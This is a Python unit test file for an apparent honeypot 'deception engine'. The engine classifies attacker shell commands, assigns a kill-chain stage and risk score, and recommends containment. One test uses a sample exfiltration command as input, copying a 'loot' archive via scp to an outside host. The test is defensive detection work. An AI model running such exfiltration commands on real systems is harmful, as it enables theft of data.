import unittest

from deception_engine.engine import DeceptionEngine


class TestDeceptionEngine(unittest.TestCase):
    def setUp(self) -> None:
        self.engine = DeceptionEngine()

    def test_recon_command_classification_and_stage_progression(self) -> None:
        result = self.engine.analyze("whoami", current_stage=0)

        self.assertEqual(result.behavior, "reconnaissance")
        self.assertEqual(result.stage, 1)
        self.assertEqual(result.decision, "allow_progress")
        self.assertEqual(result.response, "www-data")
        self.assertGreaterEqual(result.risk_score, 30)
        self.assertEqual(result.recommended_action, "continue_observation")

    def test_exfiltration_forces_final_stage(self) -> None:
        result = self.engine.analyze("scp loot.tar.gz exfil@10.0.0.8:/tmp", current_stage=2)

        self.assertEqual(result.behavior, "exfiltration")
        self.assertEqual(result.stage, 4)
        self.assertEqual(result.decision, "allow_progress")
        self.assertGreaterEqual(result.risk_score, 95)
        self.assertEqual(result.recommended_action, "trigger_containment_playbook")

    def test_unknown_command_degrades_confidence(self) -> None:
        result = self.engine.analyze("custom_binary --do-weird-thing", current_stage=1)

        self.assertEqual(result.behavior, "unknown")
        self.assertEqual(result.stage, 1)
        self.assertEqual(result.decision, "degrade_confidence")
        self.assertEqual(result.recommended_action, "collect_additional_telemetry")


if __name__ == "__main__":
    unittest.main()
